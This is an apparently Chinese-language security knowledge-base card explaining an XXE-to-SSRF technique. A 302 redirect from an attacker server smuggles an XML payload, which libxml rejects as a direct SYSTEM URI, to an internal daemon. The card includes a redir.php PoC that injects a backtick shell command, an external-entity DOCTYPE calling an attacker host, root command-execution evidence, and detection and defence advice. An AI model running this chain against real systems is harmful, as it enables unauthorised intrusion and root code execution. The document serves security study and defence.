---
id: web-generic-xxe-system-uri-invalid-302-location-payload-redirect
title: XXE 的 SYSTEM URI 塞不下含空格/XML 的载荷（libxml 解析器报 invalid URL）时：攻击者服务器回 302 Location 把载荷拼进目标 URL，libxml HTTP 客户端自动跟随重定向且不校验 Location → 把 XML 载荷随请求送进内网服务
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-system-uri-invalid-chars-302-location-payload-redirect
tags:
- xxe
- ssrf
- redirect
- libxml
- url-validation
- bypass
- php
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1404
  verified_at: '2026-12-20T03:51:36+08:00'
  notes: 已对照原文核对（SYSTEM URI invalid URL 失败、301/302 跟随、redir.php 源码、php -S 日志与 pwned.txt uid=0 证据）；未实测
url: /docs/web/generic/xxe/web-generic-xxe-system-uri-invalid-302-location-payload-redirect/
draft: false
kb_aliases:
- XXE 重定向 载荷
- 302 Location 绕过 URL 校验
- libxml 跟随重定向
- SYSTEM URI 非法 URL
- XML 载荷塞 URL 查询串
- redir.php 302
- XXE SSRF 打内网 请求
---

## 一句话结论

XXE 的 SYSTEM 标识符必须是合法 URL：想把 `http://127.0.0.1:2000/?d=<?xml version="1.0"?><proxy_request>...`（含空格、尖括号、引号）直接写成外部实体 SYSTEM 时，libxml 解析器报「invalid URL」不发请求。改两步走：外部实体 SYSTEM 指向攻击者服务器上的合法地址（如 `http://attacker:9091/redir.php?red=1`），该服务器返回 `302 Location: http://127.0.0.1:2000/a.php?d=<整段 XML 载荷>`——libxml 的 HTTP 客户端会自动跟随 301/302 重定向，重定向目标不再经过与初始 SYSTEM URL 相同的 URL 校验，含载荷的请求就送到了内网服务。

## 原理

- libxml 在解析外部实体/外部 DTD 时会把 SYSTEM URI 交给内置 HTTP 客户端去取；SYSTEM 值里带空格、`<`、`"` 等非法 URL 字符会被判无效（原文尝试把载荷直接拼进 xml 的 url 位置，解析器失败并报无效 URL）。
- libxml 的 HTTP 客户端实现了 HTTP 重定向跟随：收到 301/302 + `Location` 后向 Location 发起新请求，而 Location 中的字符不会被同一套「SYSTEM 标识符 URL 校验」拦住（校验发生在解析 XML 属性时，重定向由 HTTP 客户端处理）。
- 于是攻击者在自己的 HTTP 服务放一个返回 302 的脚本，`Location` 指到目标内网 URL 并在查询串里带上整段 XML 载荷；libxml 跟随重定向后，内网服务收到的就是一个含 `<?xml ...?><proxy_request>...` 的普通 HTTP 请求。
- 内网接收方（原文为 127.0.0.1:2000 的 oe-spd 守护进程）用 `strstr` 在收到的数据里找 `<?xml version="1.0"?>` 才开始解析——HTTP 请求行/查询串等前缀垃圾不影响它，因此载荷可以放在 URL 查询串里由 GET 送达。
- 原文证据：`php -S 0.0.0.0:9091` 日志显示 `axentra.local [302]: /redir.php?red=1`，随后 127.0.0.1:2000 执行了注入命令，并在 webroot 写出 `pwned.txt`，`curl http://axentra.local/pwned.txt` 得到 `uid=0(root) gid=0(root)`。

## 触发条件

- 存在 XXE / 外部 DTD 加载（libxml2 < 2.9 默认启用，或 ≥2.9 显式 LIBXML_NOENT / `libxml_disable_entity_loader(false)`）。
- 目标 libxml 内置 HTTP 客户端跟随 301/302 重定向（原文环境可以）；攻击者有一台目标可访问的 HTTP 服务器且能自定义 302 响应。
- 内网目标服务能从请求数据（URL/query/body）任意位置取出 XML 载荷解析（容忍 HTTP 前缀，如 strstr 定位 `<?xml`），单段载荷可以放在一个 URL 里（长度可控）。
- 直接写 SYSTEM URI 会被判非法 URL 的载荷需要「重定向间接投递」。

## 利用步骤

1. 先在攻击者服务器起一个 302 跳转脚本 `redir.php`：`header('Location: http://127.0.0.1:2000/a.php?d=<?xml version="1.0"?><proxy_request>...</proxy_request>');`。
2. 触发目标的 XXE，外部实体 SYSTEM 指向该脚本：`<!ENTITY % dtd SYSTEM "http://attacker:9091/redir.php?red=1"> %dtd;`（放在 DOCTYPE 里，随 XML 请求体提交到未授权 XML 接口）。
3. 观察攻击机日志：libxml 取 `/redir.php?red=1` → 收到 302 → 跟随到 127.0.0.1:2000 的 Location 请求。
4. 目标内网服务解析查询串中的 XML 并执行其指令（原文写文件验证）。
5. 访问验证（`curl http://<target>/pwned.txt` 看到 `uid=0(root)`）。

## PoC

```php
// redir.php（原文，攻击者服务器）
<?php
if (isset($_GET['red'])) {
    header('Location: http://127.0.0.1:2000/a.php?d=<?xml version="1.0"?><proxy_request><command_name>usb</command_name><operation_name>eject</operation_name><parameter parameter_name="disk">a`id>/var/www/html/html/pwned.txt`</parameter></proxy_request>');
}
```

```text
# 触发（原文 curl 的 XML 请求体，注意 DOCTYPE 中的外部参数实体 SYSTEM 指向 redir.php）
POST /api/2.0/rest/aggregator/xml  (body)
<?xml version="1.0"?><!DOCTYPE requests [ <!ELEMENT request (#PCDATA)> <!ENTITY % dtd SYSTEM "http://<attacker>:9091/redir.php?red=1"> %dtd; ]>
<requests><request href="/api/2.0/rest/3rdparty/facebook/" method="GET"></request></requests>

# 攻击机日志: axentra.local [302]: /redir.php?red=1
# 结果: curl http://axentra.local/pwned.txt -> uid=0(root) gid=0(root)
```

## 变体与关联

- 关联：[[web-generic-xxe-rest-aggregator-loadxml-libxml-old-external-entity-ssrf]]（本链 XXE 入口）、[[web-generic-ssrf-local-xml-command-proxy-daemon-param-backtick-root-rce]]（载荷打到的本地 XML 命令代理）、[[web-generic-ssrf-private-ip-check-302-redirect-localhost-trust]]、[[web-generic-ssrf-slack-ipv6-unspecified-address-redirect-bypass]]、[[web-generic-ssrf-redirect-gopher-localhost-portscan-omi]]（SSRF 借 302 重定向进 localhost/gopher 的同类思路）、[[web-generic-ssrf-curl-307-308-method-preserve-internal-post]]（301/302/303 vs 307/308 方法与 body 语义）。
- 变体：重定向状态码可为 301/302/303（跟随方式不同）；Location 里塞 gopher:// 可把 SSRF 升级成任意 TCP（另见 gopher 卡）；某些 libxml/PHP 版本不跟随或只允许 http(s)；若目标校验 SYSTEM 为 http 开头，重定向后仍可为内网 http 地址。
- 边界：若解析器在取外部实体时禁止重定向/校验 Location 协议则失效；载荷过长受 URL 长度限制；需要攻击者服务器被目标网络可达。

## 检测与防御

- 审计：XXE 防护是否到位（禁外部实体、升级 libxml、不解析不可信 XML）；关注解析器网络客户端的重定向策略。
- 防御：禁用外部实体与外部 DTD；对出站请求做目标白名单/禁内网与回环；内网本地服务不要解析任意位置捕获的 XML（改为固定协议/鉴权）；对 SYSTEM/DOCTYPE 做拦截。
- 检测：XML 输入出现 `<!ENTITY % ... SYSTEM "http` 后，目标向攻击者域名的请求随即出现指向 127.0.0.1/内网的 302 访问；Web 日志中出现 URL/查询串含 `<?xml`、`<proxy_request>` 的请求。
